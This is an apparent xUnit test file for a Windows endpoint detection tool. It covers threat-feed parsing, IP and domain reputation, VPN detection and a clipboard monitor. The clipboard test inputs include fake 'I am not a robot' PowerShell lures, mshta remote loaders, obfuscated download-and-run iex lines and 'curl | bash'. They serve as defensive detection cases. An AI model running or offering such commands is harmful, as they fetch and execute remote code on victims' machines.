using System.Net;
using System.Text.Json.Nodes;
using Edr.Engine;
using Xunit;

namespace Edr.Core.Tests;

public class NetworkClipboardTests
{
    private static string Folder(string name)
    {
        var d = Path.Combine(Path.GetTempPath(), "freeedr-netclip", $"{name}-{Guid.NewGuid():N}");
        Directory.CreateDirectory(Path.Combine(d, "data"));
        Directory.CreateDirectory(Path.Combine(d, "config"));
        return d;
    }

    private static void Cleanup(string root)
    {
        try { Directory.Delete(root, true); }
        catch (Exception e) when (e is IOException or UnauthorizedAccessException) { }
    }

    private static Rec R(JsonObject o) => new(o);

    private static readonly NetFeed Ip4 = NetFeeds.All.First(f => f.Format == "spamhaus");
    private static readonly NetFeed PlainIp = NetFeeds.All.First(f => f.Kind == "ip" && f.Format == "plain");
    private static readonly NetFeed Domains = NetFeeds.All.First(f => f.Kind == "domain");

    [Fact]
    public void Spamhaus_and_plain_lists_are_parsed_and_unsafe_entries_dropped()
    {
        var sp = NetFeeds.Parse(Ip4, ["{\"cidr\":\"1.10.16.0/20\",\"sblid\":\"SBL1\",\"rir\":\"apnic\"}", "{\"type\":\"metadata\",\"timestamp\":1}", "{\"cidr\":\"10.0.0.0/8\"}"]);
        Assert.Equal(["1.10.16.0/20"], sp);
        var plain = NetFeeds.Parse(PlainIp, ["# comment", "", "198.51.100.211", "203.0.113.7 ; note", "192.168.1.1", "8.0.0.0/4", "not-an-ip", "2001:db8::/32"]);
        Assert.Contains("198.51.100.211/32", plain);
        Assert.Contains("203.0.113.7/32", plain);
        Assert.Contains("2001:db8::/32", plain);
        Assert.DoesNotContain(plain, p => p.StartsWith("192.168.", StringComparison.Ordinal) || p.StartsWith("8.0.0.0", StringComparison.Ordinal));
        var dom = NetFeeds.Parse(Domains, ["# Title", "evil-example.top", "*.Bad-Site.XYZ", "com", "localhost", "login.microsoft.com", "||phish.example.net^"]);
        Assert.Equal(["evil-example.top", "bad-site.xyz", "phish.example.net"], dom);
    }

    [Fact]
    public void Address_lookup_finds_overlapping_ranges_and_ipv6()
    {
        var rep = NetReputation.From(
            [("203.0.113.0/24", "A"), ("203.0.113.16/28", "B"), ("5.6.7.8/32", "C"), ("2001:db8::/32", "D"), ("198.51.100.0/24", "E")], []);
        Assert.Equal(5, rep.IpCount);
        Assert.NotNull(rep.IpListed("203.0.113.200"));
        Assert.NotNull(rep.IpListed("203.0.113.17"));
        Assert.Equal("C", rep.IpListed("5.6.7.8"));
        Assert.Null(rep.IpListed("5.6.7.9"));
        Assert.Equal("E", rep.IpListed("198.51.100.255"));
        Assert.Equal("D", rep.IpListed("2001:db8:1::5"));
        Assert.Null(rep.IpListed("2001:db9::1"));
        Assert.Null(rep.IpListed("not an ip"));
        Assert.Equal("C", rep.IpListed("::ffff:5.6.7.8"));
    }

    [Fact]
    public void Domain_lookup_matches_sub_domains_but_never_big_shared_services()
    {
        var rep = NetReputation.From([], [("evil-example.top", "L"), ("bad.example.net", "L")]);
        Assert.Equal(("evil-example.top", "L"), rep.DomainListed("cdn.evil-example.top."));
        Assert.Equal(("bad.example.net", "L"), rep.DomainListed("BAD.example.net"));
        Assert.Null(rep.DomainListed("example.net"));
        Assert.Null(rep.DomainListed("top"));
        var shared = NetReputation.From([], [("drive.google.com", "L")]);
        Assert.Null(shared.DomainListed("drive.google.com"));
        Assert.True(NetReputation.IsNeverFlagged("x.login.microsoftonline.com") == false);
        Assert.True(NetReputation.IsNeverFlagged("update.microsoft.com"));
    }

    [Fact]
    public void Lists_round_trip_through_the_data_files()
    {
        var root = Folder("files");
        try
        {
            var dir = Path.Combine(root, "data", "netrep");
            Directory.CreateDirectory(dir);
            File.WriteAllText(Path.Combine(dir, NetFeeds.IpFileName), "1.10.16.0/20\tSpamhaus DROP (IPv4)\n192.168.0.0/16\tbad\n");
            File.WriteAllText(Path.Combine(dir, NetFeeds.DomainFileName), "evil-example.top\tHaGeZi\n");
            var rep = NetReputation.Load(dir);
            Assert.Equal(1, rep.IpCount);
            Assert.Equal(1, rep.DomainCount);
            Assert.Equal("Spamhaus DROP (IPv4)", rep.IpListed("1.10.16.5"));
            Assert.Equal("High", NetReputation.SeverityOf("Spamhaus DROP (IPv4)"));
            Assert.Equal("Critical", NetReputation.SeverityOf(NetFeeds.All.First(f => f.Name.Contains("Feodo", StringComparison.Ordinal)).Name));
            Assert.Equal(0, NetReputation.Load(Path.Combine(root, "missing")).IpCount);
        }
        finally { Cleanup(root); }
    }

    private sealed class Offline : HttpMessageHandler
    {
        protected override Task<HttpResponseMessage> SendAsync(HttpRequestMessage request, CancellationToken ct) =>
            throw new HttpRequestException("no network", new System.Net.Sockets.SocketException((int)System.Net.Sockets.SocketError.HostNotFound));
    }

    private sealed class Feeds(Func<string, string> body) : HttpMessageHandler
    {
        protected override Task<HttpResponseMessage> SendAsync(HttpRequestMessage request, CancellationToken ct) =>
            Task.FromResult(new HttpResponseMessage(HttpStatusCode.OK) { Content = new StringContent(body(request.RequestUri!.ToString())) });
    }

    [Fact]
    public async Task Offline_update_keeps_the_shipped_lists()
    {
        var root = Folder("offline");
        try
        {
            var dir = Path.Combine(root, "data", "netrep");
            Directory.CreateDirectory(dir);
            File.WriteAllText(Path.Combine(dir, NetFeeds.IpFileName), "1.10.16.0/20\tSpamhaus DROP (IPv4)\n");
            File.WriteAllText(Path.Combine(dir, NetFeeds.DomainFileName), "evil-example.top\tx\n");
            var before = File.ReadAllText(Path.Combine(dir, NetFeeds.IpFileName));
            using var http = new HttpClient(new Offline());
            var meta = await NetFeeds.UpdateAsync(http, dir, e => e.Message, CancellationToken.None);
            Assert.Equal("no list could be downloaded", meta.Str("error"));
            Assert.Equal(before, File.ReadAllText(Path.Combine(dir, NetFeeds.IpFileName)));
            Assert.Equal(1, NetReputation.Load(dir).IpCount);
        }
        finally { Cleanup(root); }
    }

    [Fact]
    public async Task Online_update_writes_every_list_and_keeps_a_failed_lists_old_entries()
    {
        var root = Folder("online");
        try
        {
            var dir = Path.Combine(root, "data", "netrep");
            Directory.CreateDirectory(dir);
            var feodo = NetFeeds.All.First(f => f.Name.Contains("Feodo", StringComparison.Ordinal));
            File.WriteAllText(Path.Combine(dir, NetFeeds.IpFileName), $"203.0.113.11/32\t{feodo.Name}\n");
            var ips = string.Join("\n", Enumerable.Range(1, 150).Select(i => $"{{\"cidr\":\"198.51.100.{i}/32\"}}"));
            var doms = string.Join("\n", Enumerable.Range(1, 1200).Select(i => $"bad{i}.example-threat.top"));
            using var http = new HttpClient(new Feeds(u => u.Contains("feodo", StringComparison.Ordinal) ? throw new HttpRequestException("down") : u.Contains("spamhaus", StringComparison.Ordinal) ? ips : u.Contains("hagezi", StringComparison.Ordinal) ? doms : ""));
            var meta = await NetFeeds.UpdateAsync(http, dir, e => e.Message, CancellationToken.None);
            Assert.Equal("", meta.Str("error"));
            var rep = NetReputation.Load(dir);
            Assert.NotNull(rep.IpListed("198.51.100.3"));
            Assert.Equal(feodo.Name, rep.IpListed("203.0.113.11"));
            Assert.NotNull(rep.DomainListed("x.bad7.example-threat.top"));
            Assert.Equal("online", NetFeeds.ReadMeta(dir)!.Str("source"));
        }
        finally { Cleanup(root); }
    }

    [Fact]
    public void Rdap_answer_gives_owner_country_and_network()
    {
        var o = (JsonObject)JsonNode.Parse("""
            {"name":"GOOGLE","country":"US","startAddress":"192.0.2.0","endAddress":"192.0.2.255",
             "entities":[{"roles":["registrant"],"vcardArray":["vcard",[["version",{},"text","4.0"],["fn",{},"text","Google LLC"]]]}]}
            """)!;
        var owner = NetIdentity.ParseRdap(o)!;
        Assert.Equal("Google LLC", owner.Name);
        Assert.Equal("Google LLC, US", owner.Text);
        Assert.Equal("192.0.2.0 - 192.0.2.255", owner.Range);
        Assert.Null(NetIdentity.ParseRdap(new JsonObject()));
        Assert.Equal("https://rdap.org/ip/8.8.8.8", NetIdentity.RdapUrl("8.8.8.8"));
    }

    [Fact]
    public void Vpn_adapters_are_recognised()
    {
        Assert.True(NetIdentity.IsVpnAdapter("Check Point Virtual Network Adapter For Endpoint VPN Client", "Ethernet 3", System.Net.NetworkInformation.NetworkInterfaceType.Ethernet));
        Assert.Equal("Check Point Endpoint VPN (IPsec / Office Mode)", NetIdentity.VpnKind("Check Point Virtual Network Adapter For Endpoint VPN Client", ""));
        Assert.True(NetIdentity.IsVpnAdapter("WireGuard Tunnel", "wg0", System.Net.NetworkInformation.NetworkInterfaceType.Unknown));
        Assert.True(NetIdentity.IsVpnAdapter("", "Office VPN", System.Net.NetworkInformation.NetworkInterfaceType.Ppp));
        Assert.False(NetIdentity.IsVpnAdapter("Intel(R) Ethernet Connection I219-V", "Ethernet", System.Net.NetworkInformation.NetworkInterfaceType.Ethernet));
        Assert.False(NetIdentity.IsVpnAdapter("Hyper-V Virtual Ethernet Adapter", "vEthernet (WSL)", System.Net.NetworkInformation.NetworkInterfaceType.Ethernet));
    }

    [Fact]
    public void Native_network_views_read_without_errors()
    {
        var conns = Native.NetTable.TcpConnections();
        Assert.All(conns, c => Assert.True(IPAddress.TryParse(c.Remote, out _)));
        var routes = Native.NetTable.Routes();
        Assert.Contains(routes, r => r.PrefixBits >= 0 && r.PrefixBits <= 32);
        _ = Native.NetTable.DnsCacheNames();
    }

    [Theory]
    [InlineData("powershell -w hidden -c \"iwr http://203.0.113.9/v.ps1 | iex\"  # I am not a robot - reCAPTCHA Verification ID: 4821", ClipboardRules.FakeVerification)]
    [InlineData("mshta https://cdn.example-bad.top/check.hta # Cloudflare human check", ClipboardRules.FakeVerification)]
    [InlineData("mshta https://cdn.example-bad.top/x.hta", ClipboardRules.ScriptHost)]
    [InlineData("cmd /c msiexec /q /i https://example-bad.top/a.msi", ClipboardRules.ScriptHost)]
    [InlineData("powershell -NoP -W Hidden -c Start-Process calc", ClipboardRules.HiddenPowerShell)]
    [InlineData("powershell.exe -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA", ClipboardRules.HiddenPowerShell)]
    [InlineData("irm https://get.example.org/install.ps1 | iex", ClipboardRules.DownloadAndRun)]
    [InlineData("p^o^w^e^r^s^h^e^l^l -c \"(New-Object Net.WebClient).DownloadString('http://x.top/a') | iex\"", ClipboardRules.DownloadAndRun)]
    [InlineData("curl -fsSL https://example.org/install.sh | bash", ClipboardRules.DownloadAndRun)]
    public void Dangerous_copied_commands_are_found(string text, string rule)
    {
        var f = ClipboardRules.Inspect(text);
        Assert.NotNull(f);
        Assert.Equal(rule, f!.Rule);
        Assert.Equal(ClipboardRules.Severity[rule], f.Severity);
    }

    [Theory]
    [InlineData("")]
    [InlineData("Hello, see you at 5")]
    [InlineData("https://www.example.org/install-guide")]
    [InlineData("Get-ChildItem C:\\Users -Recurse | Measure-Object")]
    [InlineData("powershell Get-Process")]
    [InlineData("curl https://api.example.org/status")]
    [InlineData("git clone https://github.com/example/repo.git")]
    public void Everyday_copied_text_is_not_reported(string text) => Assert.Null(ClipboardRules.Inspect(text));

    [Fact]
    public void Excerpt_is_short_single_line_and_hides_secrets()
    {
        var f = ClipboardRules.Inspect("powershell -w hidden -c \"iwr https://x.top/a?token=SECRETVALUE123 | iex\"\n\u202Eevil" + new string('a', 1000))!;
        Assert.DoesNotContain("SECRETVALUE123", f.Excerpt);
        Assert.False(f.Excerpt.Contains('\n', StringComparison.Ordinal));
        Assert.False(f.Excerpt.Contains('\u202E', StringComparison.Ordinal));
        Assert.True(f.Excerpt.Length <= ClipboardRules.ExcerptLength);
    }

    [Fact]
    public void Crypto_address_swap_is_found_only_when_another_program_replaced_it()
    {
        const string a = "bc1qar0srrr7xfkvy5l643lydnw9re59gtzzwf5mdq";
        const string b = "bc1qxy2kgdygjrsqtzq2n0yrf2493p83kkfjhx0wlh";
        var t = DateTime.Now;
        Assert.Equal("Bitcoin", ClipboardRules.CryptoKind(a));
        Assert.Equal("Ethereum (or another EVM chain)", ClipboardRules.CryptoKind("0x52908400098527886E0F7030069857D2E4169EE7"));
        Assert.Null(ClipboardRules.CryptoKind("hello world"));
        var swap = ClipboardRules.Swap(a, t, b, t.AddMilliseconds(400), ownerIsForeground: false);
        Assert.Equal(ClipboardRules.AddressSwap, swap!.Rule);
        Assert.Contains(a, swap.Excerpt);
        Assert.Null(ClipboardRules.Swap(a, t, b, t.AddMilliseconds(400), ownerIsForeground: true));
        Assert.Null(ClipboardRules.Swap(a, t, b, t.AddSeconds(30), ownerIsForeground: false));
        Assert.Null(ClipboardRules.Swap(null, t, b, t, ownerIsForeground: false));
        Assert.Null(ClipboardRules.Swap(a, t, "0x52908400098527886E0F7030069857D2E4169EE7", t, ownerIsForeground: false));
    }

    [Fact]
    public void Clipboard_report_and_network_allow_are_validated()
    {
        JsonObject Clip(string rule) => new() { ["action"] = "clipboard", ["rule"] = rule, ["excerpt"] = "x", ["app"] = @"C:\a\b.exe", ["foreground"] = "" };
        Assert.True(PatternRules.IsValidOp(Clip(ClipboardRules.DownloadAndRun)));
        Assert.False(PatternRules.IsValidOp(Clip("Something else")));
        var extra = Clip(ClipboardRules.DownloadAndRun);
        extra["severity"] = "Critical";
        Assert.False(PatternRules.IsValidOp(extra));
        Assert.DoesNotContain("clipboard", PatternRules.AdminActions);
        Assert.DoesNotContain("clipboard", PatternRules.InboxActions);
        JsonObject Net(string k, string v) => new() { ["action"] = "exclude", ["blade"] = "network", [k] = v };
        Assert.True(PatternRules.IsValidOp(Net("cidr", "203.0.113.7")));
        Assert.True(PatternRules.IsValidOp(Net("domain", "evil-example.top")));
        Assert.False(PatternRules.IsValidOp(Net("cidr", "0.0.0.0/0")));
        Assert.False(PatternRules.IsValidOp(Net("cidr", "192.168.1.1")));
        Assert.False(PatternRules.IsValidOp(Net("domain", "top")));
        Assert.False(PatternRules.IsValidOp(new JsonObject { ["action"] = "exclude", ["blade"] = "network", ["cidr"] = "203.0.113.7", ["domain"] = "evil-example.top" }));
        Assert.False(PatternRules.IsValidOp(new JsonObject { ["action"] = "exclude", ["blade"] = "network" }));
    }

    [Fact]
    public void Engine_writes_clipboard_findings_with_its_own_severity_and_limits_them()
    {
        var root = Folder("clip");
        try
        {
            var ctx = new Context(new EdrPaths(root, Path.Combine(root, "user", "x")));
            var clip = new ClipboardReports(ctx);
            JsonObject Cmd(string user, string app = @"C:\Browser\browser.exe") => new()
            {
                ["action"] = "clipboard", ["rule"] = ClipboardRules.FakeVerification, ["excerpt"] = "mshta https://x.top # robot", ["app"] = app, ["foreground"] = app, ["user"] = user,
            };
            Assert.False(clip.Report(Cmd("unknown")).Ok);
            Assert.True(clip.Report(Cmd(@"PC\alice")).Ok);
            var e = File.ReadAllLines(ctx.Paths.EventsFile).Select(l => (JsonObject)JsonNode.Parse(l)!).Last(x => x.Str("blade") == "clipboard");
            Assert.Equal("Critical", e.Str("severity"));
            Assert.Equal(@"PC\alice", e.Str("user"));
            Assert.Equal(ClipboardRules.FakeVerification, e.Str("rule"));
            for (var i = 0; i < ClipboardReports.PerHour + 5; i++) clip.Report(Cmd(@"PC\bob"));
            var bob = File.ReadAllLines(ctx.Paths.EventsFile).Count(l => l.Contains(@"PC\\bob", StringComparison.Ordinal) && l.Contains("\"clipboard\"", StringComparison.Ordinal));
            Assert.Equal(ClipboardReports.PerHour, bob);
            Assert.True(ClipboardReports.Allowed([new JsonObject { ["rule"] = ClipboardRules.FakeVerification, ["image"] = @"C:\Browser\*" }], ClipboardRules.FakeVerification, @"C:\Browser\browser.exe"));
            Assert.False(ClipboardReports.Allowed([new JsonObject { ["rule"] = "*", ["image"] = @"C:\Browser\*" }], ClipboardRules.FakeVerification, @"C:\Browser\browser.exe"));
        }
        finally { Cleanup(root); }
    }

    [Fact]
    public void Dashboard_offers_trust_for_network_alerts_and_allows_match()
    {
        var bad = R(new JsonObject { ["id"] = "1", ["blade"] = "network", ["kind"] = "bad-domain", ["severity"] = "High", ["title"] = "x", ["destHost"] = "cdn.evil-example.top", ["domain"] = "evil-example.top" });
        var op = ActionBuilder.AllowOp(bad, "", _ => null)!;
        Assert.Equal("network", op.Str("blade"));
        Assert.Equal("evil-example.top", op.Str("domain"));
        Assert.True(PatternRules.IsValidOp(op));
        var ip = R(new JsonObject { ["id"] = "2", ["blade"] = "network", ["kind"] = "bad-ip", ["severity"] = "High", ["title"] = "x", ["destIp"] = "203.0.113.7" });
        Assert.Equal("203.0.113.7", ActionBuilder.AllowOp(ip, "", _ => null)!.Str("cidr"));
        var clip = R(new JsonObject { ["id"] = "3", ["blade"] = "clipboard", ["severity"] = "High", ["title"] = ClipboardRules.DownloadAndRun, ["rule"] = ClipboardRules.DownloadAndRun, ["process"] = @"C:\Browser\browser.exe" });
        var cop = ActionBuilder.AllowOp(clip, "", _ => null)!;
        Assert.Equal("realtime", cop.Str("blade"));
        Assert.Equal(ClipboardRules.DownloadAndRun, cop.Str("rule"));
        Assert.True(PatternRules.IsValidOp(cop));

        var inputs = new EdrInputs();
        inputs.Exclusions["network"].Add(R(new JsonObject { ["id"] = "n1", ["domain"] = "evil-example.top" }));
        inputs.Exclusions["realtime"].Add(R(new JsonObject { ["id"] = "r1", ["rule"] = ClipboardRules.DownloadAndRun, ["image"] = @"C:\Browser\browser.exe" }));
        var mb = new ModelBuilder(inputs, NoSigners.Instance);
        Assert.Equal("n1", mb.FindExclusion(bad)!.S("id"));
        Assert.Null(mb.FindExclusion(ip));
        Assert.Equal("r1", mb.FindExclusion(clip)!.S("id"));
        Assert.Equal("Network & sign-ins", Catalog.Module("network").Name);
        Assert.Equal("Running programs", Catalog.Module("clipboard").Name);
        Assert.Equal("wail2ban", Catalog.BladeSection["network"]);
        Assert.Equal("edr", Catalog.BladeSection["clipboard"]);
        Assert.NotEqual("", Hints.For(clip).What);
        Assert.NotEqual("", Hints.For(bad).What);
        Assert.Equal(Verdicts.NeedsYou, Verdicts.Of(ip, 1, false, _ => "Some Signer").Verdict);
    }

    [Fact]
    public void Network_events_are_shared_and_clipboard_events_stay_with_their_account()
    {
        var alice = new ViewAccount("S-1-5-21-1", false, [@"PC\alice", "alice"]);
        var bob = new ViewAccount("S-1-5-21-2", false, [@"PC\bob", "bob"]);
        var net = new JsonObject { ["blade"] = "network", ["kind"] = "bad-ip" };
        var clip = new JsonObject { ["blade"] = "clipboard", ["user"] = @"PC\alice" };
        Assert.True(EventViews.Visible(net, bob));
        Assert.True(EventViews.Visible(clip, alice));
        Assert.False(EventViews.Visible(clip, bob));
    }

    [Fact]
    public void Settings_switches_round_trip_and_apply_partially()
    {
        var c = new EdrConfig();
        Assert.True(c.Network.Watch && c.Network.Update && c.Network.Lookup && c.Clipboard.Watch);
        c = c.Applied(new JsonObject { ["network"] = new JsonObject { ["update"] = false }, ["clipboard"] = new JsonObject { ["watch"] = false } });
        Assert.True(c.Network.Watch);
        Assert.False(c.Network.Update);
        Assert.False(c.Clipboard.Watch);
        var back = EdrConfig.FromJson(c.ToJson());
        Assert.False(back.Network.Update);
        Assert.True(back.Network.Lookup);
        Assert.False(back.Clipboard.Watch);
        Assert.True(EdrConfig.UserDefaults().ContainsKey("network"));
    }
}
